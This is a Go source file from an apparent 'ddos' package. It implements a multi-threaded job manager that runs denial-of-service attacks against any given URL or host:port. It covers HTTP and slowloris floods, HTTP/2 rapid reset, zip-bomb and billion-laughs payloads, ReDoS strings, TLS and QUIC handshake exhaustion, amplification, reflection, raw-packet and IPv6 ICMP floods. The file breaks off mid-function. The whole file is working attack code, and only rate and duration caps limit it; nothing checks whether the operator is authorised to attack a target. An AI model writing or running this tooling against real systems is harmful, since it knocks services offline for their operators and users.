package ddos

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	quic "github.com/quic-go/quic-go"
	"github.com/quic-go/quic-go/http3"
)

var (
	ErrInvalid  = errors.New("invalid ddos request")
	ErrBusy     = errors.New("ddos node is at max jobs")
	ErrNotFound = errors.New("ddos job not found")
)

// Manager is the in-process node job manager. Its jobs are intentionally
// in-memory: after a process restart old jobs are never shown as running.
type Manager struct {
	mu     sync.Mutex
	jobs   map[string]*job
	limits Limits
	next   atomic.Uint64
}

type job struct {
	id      string
	req     JobRequest
	cancel  context.CancelFunc
	started time.Time
	ends    time.Time

	sent, ok, errs, bytes atomic.Int64
	packets               atomic.Int64
	connsOpened           atomic.Int64
	connsActive           atomic.Int64
	framesSent            atomic.Int64
	hsStarted             atomic.Int64
	hsOK                  atomic.Int64
	hsFailed              atomic.Int64
	streams               atomic.Int64
	timeouts              atomic.Int64
	dropped               atomic.Int64
	active                atomic.Int64
	state                 atomic.Value
	stopReason            atomic.Value
	errText               atomic.Value
	endedAt               atomic.Int64
	done                  chan struct{}
	ipsecMu               sync.Mutex
	ipsecConn             *net.UDPConn
}

// NewManager creates a manager with safe defaults.
func NewManager(l Limits) *Manager {
	if l.MaxConcurrency <= 0 {
		l.MaxConcurrency = 64
	}
	if l.MaxDurationSec <= 0 {
		l.MaxDurationSec = 300
	}
	if l.MaxJobs <= 0 {
		l.MaxJobs = 4
	}
	return &Manager{jobs: make(map[string]*job), limits: l}
}

func (m *Manager) Limits() Limits                          { return m.limits }
func (m *Manager) Caps() DDoSCaps                          { return DetectCaps() }
func (m *Manager) Capabilities() []string                  { return AvailableMethodIDs(m.Caps()) }
func (m *Manager) MethodSpecs() []MethodSpec               { return MethodSpecs(m.Caps()) }
func (m *Manager) UnavailableMethods() []UnavailableMethod { return UnavailableMethods(m.Caps()) }

func newJobID() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return "ddos-" + hex.EncodeToString(b)
}

// Start validates and clamps a request, then runs bounded HTTP workers.
func (m *Manager) Start(parent context.Context, req JobRequest) (JobStatus, error) {
	req.Method = strings.ToLower(strings.TrimSpace(req.Method))
	sp, ok := LookupSpec(req.Method)
	if !ok || !methodAvailable(sp, m.Caps()) {
		return JobStatus{}, fmt.Errorf("%w: unsupported method", ErrInvalid)
	}
	switch sp.TargetKind {
	case "url":
		u, err := url.Parse(strings.TrimSpace(req.Target))
		if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
			return JobStatus{}, fmt.Errorf("%w: target must be an http(s) URL", ErrInvalid)
		}
	case "host_port":
		host, port, err := net.SplitHostPort(strings.TrimSpace(req.Target))
		if err != nil || host == "" || port == "" {
			return JobStatus{}, fmt.Errorf("%w: target must be host:port", ErrInvalid)
		}
	default:
		return JobStatus{}, fmt.Errorf("%w: unsupported target kind", ErrInvalid)
	}
	if req.PayloadSize < 0 || req.PayloadSize > 65507 {
		return JobStatus{}, fmt.Errorf("%w: payload_size out of range", ErrInvalid)
	}
	if req.DurationSec <= 0 {
		return JobStatus{}, fmt.Errorf("%w: duration_sec required", ErrInvalid)
	}
	if req.Concurrency <= 0 {
		return JobStatus{}, fmt.Errorf("%w: concurrency required", ErrInvalid)
	}
	if req.RatePPS < 0 {
		return JobStatus{}, fmt.Errorf("%w: rate_pps must be >= 0", ErrInvalid)
	}
	if req.DurationSec > m.limits.MaxDurationSec {
		req.DurationSec = m.limits.MaxDurationSec
	}
	if req.Concurrency > m.limits.MaxConcurrency {
		req.Concurrency = m.limits.MaxConcurrency
	}
	if m.limits.MaxPPS > 0 && (req.RatePPS == 0 || req.RatePPS > m.limits.MaxPPS) {
		req.RatePPS = m.limits.MaxPPS
	}
	if sp.Category == "amplification" {
		if err := ValidateAmplificationRequest(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if sp.Category == "l2" {
		if err := ValidateL2Request(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if IsIPv6FullMethod(req.Method) {
		if err := ValidateIPv6Request(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if IsIPv4FragmentMethod(req.Method) {
		if err := ValidateIPv4FragmentRequest(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if IsAdvancedRawMethod(req.Method) {
		if err := ValidateAdvancedRawRequest(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if req.Method == "ipsec_sa_exhaust" {
		if err := ValidateIPSecRequest(&req, req.Method); err != nil {
			return JobStatus{}, err
		}
	}
	if req.Method == "reflection_multi" {
		if err := ValidateReflectionMultiRequest(&req); err != nil {
			return JobStatus{}, err
		}
	}

	m.mu.Lock()
	active := 0
	for _, j := range m.jobs {
		st, _ := j.state.Load().(string)
		if st == "running" || st == "queued" || st == "stopping" {
			active++
		}
	}
	if active >= m.limits.MaxJobs {
		m.mu.Unlock()
		return JobStatus{}, ErrBusy
	}
	ctx, cancel := context.WithTimeout(parent, time.Duration(req.DurationSec)*time.Second)
	j := &job{id: newJobID(), req: req, cancel: cancel, started: time.Now(), ends: time.Now().Add(time.Duration(req.DurationSec) * time.Second), done: make(chan struct{})}
	j.state.Store("running")
	j.stopReason.Store("")
	j.errText.Store("")
	m.jobs[j.id] = j
	m.mu.Unlock()

	go m.run(ctx, j)
	return m.status(j), nil
}

func (m *Manager) run(ctx context.Context, j *job) {
	defer close(j.done)
	defer j.cancel()
	defer func() {
		j.ipsecMu.Lock()
		if j.ipsecConn != nil {
			_ = j.ipsecConn.Close()
			j.ipsecConn = nil
		}
		j.ipsecMu.Unlock()
	}()
	body := []byte(j.req.Body)
	if j.req.PayloadSize > len(body) {
		body = append(body, []byte(strings.Repeat("x", j.req.PayloadSize-len(body)))...)
	}
	if j.req.Method == "udp_flood" && len(body) == 0 {
		body = []byte(strings.Repeat("x", 64))
	}
	client := &http.Client{Timeout: 8 * time.Second}
	var wg sync.WaitGroup
	interval := time.Duration(0)
	if j.req.RatePPS > 0 {
		interval = time.Second * time.Duration(j.req.Concurrency) / time.Duration(j.req.RatePPS)
	}
	for i := 0; i < j.req.Concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			j.active.Add(1)
			defer j.active.Add(-1)
			var tick *time.Ticker
			if interval > 0 {
				tick = time.NewTicker(interval)
				defer tick.Stop()
			}
			for {
				if ctx.Err() != nil {
					return
				}
				if tick != nil {
					select {
					case <-ctx.Done():
						return
					case <-tick.C:
					}
				}
				j.sent.Add(1)
				executeOne(ctx, j, body, client)
				if tick == nil {
					runtimeGosched()
				}
			}
		}()
	}
	wg.Wait()
	state := "completed"
	if ctx.Err() == context.DeadlineExceeded {
		state = "completed"
	} else if ctx.Err() != nil {
		state = "stopped"
	}
	if reason, _ := j.stopReason.Load().(string); reason != "" && state == "completed" {
		state = "stopped"
	}
	j.state.Store(state)
	j.endedAt.Store(time.Now().UnixNano())
}

func optStr(j *job, section, key, def string) string {
	if m, ok := j.req.Options[section].(map[string]any); ok {
		if v, ok := m[key].(string); ok && v != "" {
			return v
		}
	}
	return def
}

func optInt(j *job, section, key string, def int) int {
	if m, ok := j.req.Options[section].(map[string]any); ok {
		if v, ok := m[key].(float64); ok {
			return int(v)
		}
	}
	return def
}

func optList(j *job, section, key string) []string {
	if m, ok := j.req.Options[section].(map[string]any); ok {
		if arr, ok := m[key].([]any); ok {
			out := make([]string, 0, len(arr))
			for _, x := range arr {
				if s, ok := x.(string); ok {
					out = append(out, s)
				}
			}
			return out
		}
		if arr, ok := m[key].([]string); ok {
			return arr
		}
	}
	return nil
}

func holdConn(ctx context.Context, conn net.Conn, hold int) {
	if hold <= 0 {
		hold = 1
	}
	t := time.NewTimer(time.Duration(hold) * time.Second)
	defer t.Stop()
	select {
	case <-ctx.Done():
	case <-t.C:
	}
}

func executeOne(ctx context.Context, j *job, body []byte, client *http.Client) {
	m := j.req.Method
	fail := func() { j.errs.Add(1) }
	okData := func(n int64) { j.ok.Add(1); j.bytes.Add(int64(n)) }
	switch {
	case m == "reflection_multi":
		n, err := sendReflectionMulti(j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case IsAdvancedRawMethod(m):
		n, err := sendAdvancedRawJob(ctx, j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "ipsec_sa_exhaust":
		n, err := sendIPSecPacket(ctx, j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case IsIPv4FragmentMethod(m):
		packets, n, err := sendIPv4FragmentJob(j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(int64(packets))
		okData(int64(n))
	case IsIPv6FullMethod(m):
		packets, n, err := sendIPv6FullJob(j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(int64(packets))
		okData(int64(n))
	case IsAmplificationMethod(m):
		n, err := sendAmplificationPacket(j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case IsL2Method(m):
		n, err := sendL2Packet(j)
		if err != nil {
			j.errText.Store(err.Error())
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "zip_bomb_upload":
		lim := optInt(j, "resource", "uncompressed_limit", 1<<20)
		if lim < 1024 {
			lim = 1024
		}
		if lim > 8<<20 {
			lim = 8 << 20
		}
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		chunk := make([]byte, 1024)
		for n := 0; n < lim; n += len(chunk) {
			_, _ = zw.Write(chunk)
		}
		_ = zw.Close()
		req, err := http.NewRequestWithContext(ctx, "POST", j.req.Target, bytes.NewReader(buf.Bytes()))
		if err != nil {
			fail()
			return
		}
		req.Header.Set("Content-Type", "application/gzip")
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		resp.Body.Close()
		okData(int64(buf.Len()))
	case m == "tcp_udp_mix":
		tw := optInt(j, "mix", "tcp_weight", 50)
		if tw < 0 {
			tw = 0
		}
		if tw > 100 {
			tw = 100
		}
		if int(j.sent.Load())%100 < tw {
			c, err := (&net.Dialer{Timeout: 2 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
			if err != nil {
				fail()
				return
			}
			c.Close()
			j.connsOpened.Add(1)
		} else {
			c, err := (&net.Dialer{Timeout: 2 * time.Second}).DialContext(ctx, "udp", j.req.Target)
			if err != nil {
				fail()
				return
			}
			if len(body) == 0 {
				body = []byte("x")
			}
			_, _ = c.Write(body)
			c.Close()
			j.packets.Add(1)
		}
		okData(int64(len(body)))
	case m == "tls_http2_mix":
		cm := "http_get"
		if int(j.sent.Load())%100 < optInt(j, "mixed", "http2_ratio", 50) {
			cm = "http2_rapid_reset"
		}
		if cm == "http2_rapid_reset" {
			if u, e := url.Parse(j.req.Target); e != nil || u.Scheme != "https" {
				cm = "http_get"
			}
		}
		cr := j.req
		cr.Method = cm
		cr.Vectors = nil
		child := &job{id: j.id + "-m", req: cr, cancel: func() {}, started: j.started, ends: j.ends}
		executeOne(ctx, child, body, client)
		j.ok.Add(child.ok.Load())
		j.errs.Add(child.errs.Load())
		j.bytes.Add(child.bytes.Load())
		j.streams.Add(child.streams.Load())
		j.framesSent.Add(child.framesSent.Load())
		return
	case m == "slow_plus_flood":
		cm := "http_get"
		if int(j.sent.Load())%100 < optInt(j, "mixed", "slow_ratio", 50) {
			cm = "http_slowloris"
		}
		cr := j.req
		cr.Method = cm
		cr.Vectors = nil
		child := &job{id: j.id + "-m", req: cr, cancel: func() {}, started: j.started, ends: j.ends}
		executeOne(ctx, child, body, client)
		j.ok.Add(child.ok.Load())
		j.errs.Add(child.errs.Load())
		j.bytes.Add(child.bytes.Load())
		j.connsOpened.Add(child.connsOpened.Load())
		j.connsActive.Add(child.connsActive.Load())
		j.framesSent.Add(child.framesSent.Load())
		return
	case m == "multi_vector":
		vs := j.req.Vectors
		if len(vs) == 0 {
			fail()
			return
		}
		total := 0
		for _, cand := range vs {
			w := cand.Weight
			if w <= 0 {
				w = 1
			}
			total += w
		}
		pick := int(j.sent.Load()) % total
		var v VectorSpec
		for _, cand := range vs {
			w := cand.Weight
			if w <= 0 {
				w = 1
			}
			if pick < w {
				v = cand
				break
			}
			pick -= w
		}
		if v.Method == "" || v.Method == "multi_vector" {
			fail()
			return
		}
		cr := j.req
		cr.Method = v.Method
		cr.Options = v.Options
		cr.Vectors = nil
		child := &job{id: j.id + "-v", req: cr, cancel: func() {}, started: j.started, ends: j.ends}
		executeOne(ctx, child, body, client)
		j.ok.Add(child.ok.Load())
		j.errs.Add(child.errs.Load())
		j.bytes.Add(child.bytes.Load())
		j.packets.Add(child.packets.Load())
		j.framesSent.Add(child.framesSent.Load())
		j.connsOpened.Add(child.connsOpened.Load())
		j.hsStarted.Add(child.hsStarted.Load())
		j.hsOK.Add(child.hsOK.Load())
		j.hsFailed.Add(child.hsFailed.Load())
		return
	case m == "regex_redos_flood":
		param := optStr(j, "resource", "param", "q")
		u, err := url.Parse(j.req.Target)
		if err != nil {
			fail()
			return
		}
		q := u.Query()
		q.Set(param, strings.Repeat("a", 20000)+"!")
		u.RawQuery = q.Encode()
		req, err := http.NewRequestWithContext(ctx, "GET", u.String(), nil)
		if err != nil {
			fail()
			return
		}
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		okData(n)
	case m == "xml_billion_laughs":
		depth := optInt(j, "resource", "entity_depth", 6)
		if depth < 1 {
			depth = 1
		}
		if depth > 12 {
			depth = 12
		}
		var sb strings.Builder
		sb.WriteString(`<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">`)
		for i := 1; i <= depth; i++ {
			prev := "lol"
			if i > 1 {
				prev = fmt.Sprintf("lol%d", i-1)
			}
			sb.WriteString(fmt.Sprintf(`<!ENTITY lol%d "&%s;&%s;&%s;&%s;&%s;">`, i, prev, prev, prev, prev, prev))
			sb.WriteString("")
		}
		sb.WriteString(`]><root>` + strings.Repeat("&lol"+fmt.Sprint(depth)+";", 64) + `</root>`)
		req, err := http.NewRequestWithContext(ctx, "POST", j.req.Target, strings.NewReader(sb.String()))
		if err != nil {
			fail()
			return
		}
		req.Header.Set("Content-Type", "application/xml")
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		resp.Body.Close()
		if resp.StatusCode >= 200 && resp.StatusCode < 500 {
			okData(int64(sb.Len()))
		} else {
			fail()
		}
	case m == "websocket_frame_flood" || m == "websocket_slowclose":
		u, err := url.Parse(j.req.Target)
		if err != nil || (u.Scheme != "ws" && u.Scheme != "wss") {
			fail()
			return
		}
		host := u.Hostname()
		port := u.Port()
		if port == "" {
			if u.Scheme == "wss" {
				port = "443"
			} else {
				port = "80"
			}
		}
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", net.JoinHostPort(host, port))
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		if u.Scheme == "wss" {
			tc := tls.Client(c, &tls.Config{ServerName: host, InsecureSkipVerify: true})
			if err := tc.HandshakeContext(ctx); err != nil {
				fail()
				return
			}
			defer tc.Close()
			c = tc
		}
		keyB := make([]byte, 16)
		_, _ = rand.Read(keyB)
		key := base64.StdEncoding.EncodeToString(keyB)
		path := u.RequestURI()
		if path == "" {
			path = "/"
		}
		_, _ = c.Write([]byte("GET " + path + " HTTP/1.1\r\nHost: " + u.Host + "\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: " + key + "\r\nSec-WebSocket-Version: 13\r\n\r\n"))
		_ = c.SetReadDeadline(time.Now().Add(2 * time.Second))
		buf := make([]byte, 256)
		_, _ = c.Read(buf)
		_ = c.SetReadDeadline(time.Time{})
		j.connsOpened.Add(1)
		j.connsActive.Add(1)
		defer j.connsActive.Add(-1)
		if m == "websocket_slowclose" {
			holdConn(ctx, c, optInt(j, "slow", "hold_seconds", 20))
			okData(0)
			return
		}
		sz := optInt(j, "websocket", "payload_size", 64)
		if sz < 1 {
			sz = 1
		}
		if sz > 65535 {
			sz = 65535
		}
		frame := make([]byte, 4+4)
		frame[0] = 0x82
		frame[1] = 0x80
		binary.BigEndian.PutUint32(frame[2:6], uint32(time.Now().UnixNano())) // masked 32-bit length unsupported; use small 7-bit
		if sz <= 125 {
			frame = []byte{0x82, 0x80 | byte(sz), 1, 2, 3, 4}
			frame = append(frame, []byte(strings.Repeat("x", sz))...)
		} else {
			frame = []byte{0x82, 0x80 | 126, byte(sz >> 8), byte(sz), 1, 2, 3, 4}
			frame = append(frame, []byte(strings.Repeat("x", sz))...)
		}
		if _, err := c.Write(frame); err != nil {
			fail()
			return
		}
		j.framesSent.Add(1)
		okData(int64(len(frame)))
	case strings.HasPrefix(m, "http2_") || m == "grpc_stream_flood":
		if err := runHTTP2(ctx, j); err != nil {
			fail()
			return
		}
		okData(0)
	case m == "http_get" || m == "http_post" || m == "http_head" || m == "http_options":
		method := map[string]string{"http_get": "GET", "http_post": "POST", "http_head": "HEAD", "http_options": "OPTIONS"}[m]
		var rdr io.Reader
		if m == "http_post" {
			rdr = strings.NewReader(string(body))
		}
		req, err := http.NewRequestWithContext(ctx, method, j.req.Target, rdr)
		if err != nil {
			fail()
			return
		}
		for k, v := range j.req.Headers {
			req.Header.Set(k, v)
		}
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 8<<20))
		_ = resp.Body.Close()
		if resp.StatusCode >= 200 && resp.StatusCode < 400 {
			okData(n + int64(len(body)))
		} else {
			fail()
		}
	case m == "http_junk":
		u, err := url.Parse(j.req.Target)
		if err != nil {
			fail()
			return
		}
		host := u.Host
		if !strings.Contains(host, ":") {
			if u.Scheme == "https" {
				host += ":443"
			} else {
				host += ":80"
			}
		}
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", host)
		if err != nil {
			fail()
			return
		}
		_ = c.SetDeadline(time.Now().Add(3 * time.Second))
		line := optStr(j, "http", "junk_line", "GET / HTTP/1.0")
		n, err := c.Write([]byte(line + "\r\nHost: " + u.Host + "\r\nX-Junk: " + strings.Repeat("x", 64) + "\r\n\r\n"))
		_ = c.Close()
		if err != nil {
			fail()
			return
		}
		okData(int64(n))
	case m == "graphql_complexity_flood":
		depth := optInt(j, "graphql", "depth", 8)
		if depth < 1 {
			depth = 1
		}
		if depth > 24 {
			depth = 24
		}
		aliases := optInt(j, "graphql", "aliases", 32)
		if aliases < 1 {
			aliases = 1
		}
		if aliases > 256 {
			aliases = 256
		}
		inner := "id"
		for i := 0; i < depth; i++ {
			inner = "child { " + inner + " }"
		}
		var sb strings.Builder
		sb.WriteString("query { ")
		for i := 0; i < aliases; i++ {
			sb.WriteString(fmt.Sprintf("a%d: __typename ", i))
		}
		sb.WriteString(inner + " }")
		body := fmt.Sprintf(`{"query":%q}`, sb.String())
		req, err := http.NewRequestWithContext(ctx, "POST", j.req.Target, strings.NewReader(body))
		if err != nil {
			fail()
			return
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		okData(n + int64(len(body)))
	case m == "http_range_flood" || m == "http_cookie_bomb" || m == "http_header_bomb" || m == "http_cc_multi":
		target := j.req.Target
		if m == "http_cc_multi" {
			if urls := optList(j, "http", "urls"); len(urls) > 0 {
				target = urls[int(time.Now().UnixNano())%len(urls)]
			}
		}
		req, err := http.NewRequestWithContext(ctx, "GET", target, nil)
		if err != nil {
			fail()
			return
		}
		if m == "http_range_flood" {
			req.Header.Set("Range", "bytes=0-"+strings.Repeat("9", optInt(j, "http", "range_size", 1024)%9+1))
		}
		if m == "http_cookie_bomb" {
			req.Header.Set("Cookie", strings.Repeat("a="+strings.Repeat("x", optInt(j, "http", "cookie_size", 64))+"; ", optInt(j, "http", "cookie_count", 20)))
		}
		if m == "http_header_bomb" {
			for i := 0; i < optInt(j, "http", "header_count", 20); i++ {
				req.Header.Set(fmt.Sprintf("X-Flood-%d", i), strings.Repeat("x", optInt(j, "http", "header_size", 64)))
			}
		}
		resp, err := client.Do(req)
		if err != nil {
			fail()
			return
		}
		n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
		_ = resp.Body.Close()
		if resp.StatusCode >= 200 && resp.StatusCode < 400 {
			okData(int64(n))
		} else {
			fail()
		}
	case m == "http_pipeline_flood":
		u, err := url.Parse(j.req.Target)
		if err != nil {
			fail()
			return
		}
		host := u.Host
		if !strings.Contains(host, ":") {
			if u.Scheme == "https" {
				host += ":443"
			} else {
				host += ":80"
			}
		}
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", host)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(time.Duration(j.req.DurationSec+2) * time.Second))
		depth := optInt(j, "http", "pipeline_depth", 32)
		if depth < 1 {
			depth = 1
		}
		if depth > 256 {
			depth = 256
		}
		var sb strings.Builder
		for i := 0; i < depth; i++ {
			sb.WriteString("GET " + u.RequestURI() + " HTTP/1.1\r\nHost: " + u.Host + "\r\nConnection: keep-alive\r\n\r\n")
		}
		if _, err := c.Write([]byte(sb.String())); err != nil {
			fail()
			return
		}
		j.connsOpened.Add(1)
		okData(int64(sb.Len()))
	case strings.HasPrefix(m, "http_slow") || m == "http_multipart_slow":
		u, _ := url.Parse(j.req.Target)
		host := u.Host
		if !strings.Contains(host, ":") {
			if u.Scheme == "https" {
				host += ":443"
			} else {
				host += ":80"
			}
		}
		d := &net.Dialer{Timeout: 3 * time.Second}
		conn, err := d.DialContext(ctx, "tcp", host)
		if err != nil {
			fail()
			return
		}
		if u.Scheme == "https" {
			tc := tls.Client(conn, &tls.Config{ServerName: u.Hostname(), InsecureSkipVerify: true})
			if err := tc.HandshakeContext(ctx); err != nil {
				conn.Close()
				fail()
				return
			}
			conn = tc
		}
		defer conn.Close()
		j.active.Add(1)
		defer j.active.Add(-1)
		if m == "http_slowloris" {
			_, _ = conn.Write([]byte("GET " + u.RequestURI() + " HTTP/1.1\r\nHost: " + u.Host + "\r\n"))
		} else if m == "http_slowpost" {
			_, _ = conn.Write([]byte("POST " + u.RequestURI() + " HTTP/1.1\r\nHost: " + u.Host + "\r\nContent-Length: 1000000\r\n\r\n"))
		} else if m == "http_multipart_slow" {
			_, _ = conn.Write([]byte("POST " + u.RequestURI() + " HTTP/1.1\r\nHost: " + u.Host + "\r\nContent-Type: multipart/form-data; boundary=----flood\r\nContent-Length: 1000000\r\n\r\n------flood\r\nContent-Disposition: form-data; name=\"file\"; filename=\"a\"\r\n\r\n"))
		} else {
			_, _ = conn.Write([]byte("GET " + u.RequestURI() + " HTTP/1.1\r\nHost: " + u.Host + "\r\n\r\n"))
		}
		interval := time.Duration(optInt(j, "slow", "interval_ms", 500)) * time.Millisecond
		hold := optInt(j, "slow", "hold_seconds", 30)
		count := optInt(j, "slow", "header_count", 20)
		tick := time.NewTicker(interval)
		defer tick.Stop()
		for i := 0; i < count || m == "http_slowread"; i++ {
			select {
			case <-ctx.Done():
				return
			case <-tick.C:
			}
			if m == "http_slowpost" {
				_, _ = conn.Write([]byte("x"))
				if i > hold*1000/max(1, int(interval.Milliseconds())) {
					break
				}
			} else if m != "http_slowread" {
				_, _ = conn.Write([]byte(fmt.Sprintf("X-Slow-%d: %d\r\n", i, i)))
			}
			if m == "http_slowread" && time.Since(j.started) > time.Duration(hold)*time.Second {
				break
			}
		}
		okData(0)
	case m == "tls_record_flood":
		u, _ := url.Parse("https://" + j.req.Target)
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		sz := optInt(j, "tls", "record_size", 512)
		if sz < 1 {
			sz = 1
		}
		if sz > 16384 {
			sz = 16384
		}
		hdr := []byte{0x17, 0x03, 0x03, byte(sz >> 8), byte(sz)}
		rec := append(hdr, []byte(strings.Repeat("x", sz))...)
		_ = u
		if _, err := c.Write(rec); err != nil {
			fail()
			return
		}
		j.framesSent.Add(1)
		okData(int64(len(rec)))
	case m == "tls_slow_handshake":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		_, _ = c.Write([]byte{0x16, 0x03, 0x01, 0x00, 0x50, 0x01})
		j.connsOpened.Add(1)
		j.connsActive.Add(1)
		defer j.connsActive.Add(-1)
		holdConn(ctx, c, optInt(j, "slow", "hold_seconds", 20))
		okData(0)
	case m == "tls_handshake_flood" || m == "tls_clienthello_flood" || m == "tls_session_resumption_flood":
		sni := optStr(j, "tls", "sni", "")
		if u, err := url.Parse(j.req.Target); err == nil && u.Hostname() != "" {
			sni = u.Hostname()
		}
		if sni == "" {
			host, _, _ := net.SplitHostPort(j.req.Target)
			sni = host
		}
		if snis := optList(j, "tls", "sni_list"); len(snis) > 0 {
			sni = snis[int(time.Now().UnixNano())%len(snis)]
		}
		d := &net.Dialer{Timeout: 2 * time.Second}
		c, err := tls.DialWithDialer(d, "tcp", j.req.Target, &tls.Config{ServerName: sni, InsecureSkipVerify: true})
		if err != nil {
			fail()
			return
		}
		c.Close()
		j.hsStarted.Add(1)
		j.hsOK.Add(1)
		okData(0)
	case m == "raw_packet_flood":
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		packet, err := BuildRawTemplate(optStr(j, "raw", "packet_hex", ""), optStr(j, "raw", "packet_base64", ""))
		if err != nil {
			fail()
			return
		}
		if err := sendRawIPv4Full(packet, net.ParseIP(host)); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(len(packet)))
	case m == "http3_request_flood":
		tr := &http3.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
		cl := &http.Client{Transport: tr, Timeout: 8 * time.Second}
		var rdr io.Reader
		if len(body) > 0 {
			rdr = bytes.NewReader(body)
		}
		req, err := http.NewRequestWithContext(ctx, optStr(j, "http3", "method", "GET"), j.req.Target, rdr)
		if err != nil {
			fail()
			return
		}
		for k, v := range j.req.Headers {
			req.Header.Set(k, v)
		}
		resp, err := cl.Do(req)
		if err != nil {
			tr.Close()
			fail()
			return
		}
		n, _ := io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		tr.Close()
		okData(n)
	case m == "quic_handshake_exhaust":
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		hctx, cancel := context.WithTimeout(ctx, 5*time.Second)
		defer cancel()
		sni := optStr(j, "quic", "sni", host)
		if sni == "" {
			sni = host
		}
		conn, err := quic.DialAddr(hctx, j.req.Target, &tls.Config{ServerName: sni, InsecureSkipVerify: true, NextProtos: []string{"h3"}}, &quic.Config{HandshakeIdleTimeout: 3 * time.Second})
		j.hsStarted.Add(1)
		if err != nil {
			j.hsFailed.Add(1)
			fail()
			return
		}
		j.hsOK.Add(1)
		_ = conn.CloseWithError(0, "")
		okData(0)
	case m == "ipv6_dhcpv6_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp6", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		mt := optInt(j, "dhcpv6", "msg_type", 1)
		if mt < 1 || mt > 255 {
			mt = 1
		}
		p := make([]byte, 32)
		p[0] = byte(mt)
		_, _ = rand.Read(p[4:28])
		p[1] = 0
		p[2] = 1
		p[3] = 0
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "ipv6_icmp_flood" || m == "ipv6_nd_flood" || m == "ipv6_rs_flood" || m == "ipv6_mld_flood" || m == "ipv6_ra_flood":
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		dst := net.ParseIP(host)
		if dst == nil {
			fail()
			return
		}
		uc, err := net.Dial("udp6", j.req.Target)
		if err != nil {
			fail()
			return
		}
		src := uc.LocalAddr().(*net.UDPAddr).IP
		uc.Close()
		pc, err := net.ListenPacket("ip6:58", "::")
		if err != nil {
			fail()
			return
		}
		defer pc.Close()
		sz := optInt(j, "ipv6", "payload_size", 32)
		if sz < 8 {
			sz = 8
		}
		if sz > 1400 {
			sz = 1400
		}
		p := make([]byte, sz)
		if m == "ipv6_nd_flood" {
			if sz < 32 {
				p = make([]byte, 32)
				sz = 32
			}
			p[0] = 135
			target := optStr(j, "ipv6", "target_addr", host)
			if tip := net.ParseIP(target).To16(); tip != nil {
				copy(p[8:24], tip)
			}
		} else {
			p[0] = 128
			if m == "ipv6_rs_flood" {
				p[0] = 133
			}
			if m == "ipv6_mld_flood" {
				p[0] = 130
			}
			if m == "ipv6_ra_flood" {
				p[0] = 134
			}
		}
		p[1] = 0
		binary.BigEndian.PutUint16(p[4:6], uint16(time.Now().UnixNano()))
		if m != "ipv6_nd_flood" && m != "ipv6_rs_flood" && m != "ipv6_mld_flood" && m != "ipv6_ra_flood" {
			copy(p[8:], []byte("RainCough"))
		}
		pseudo := make([]byte, 40)
		copy(pseudo[0:16], src.To16())
		copy(pseudo[16:32], dst.To16())
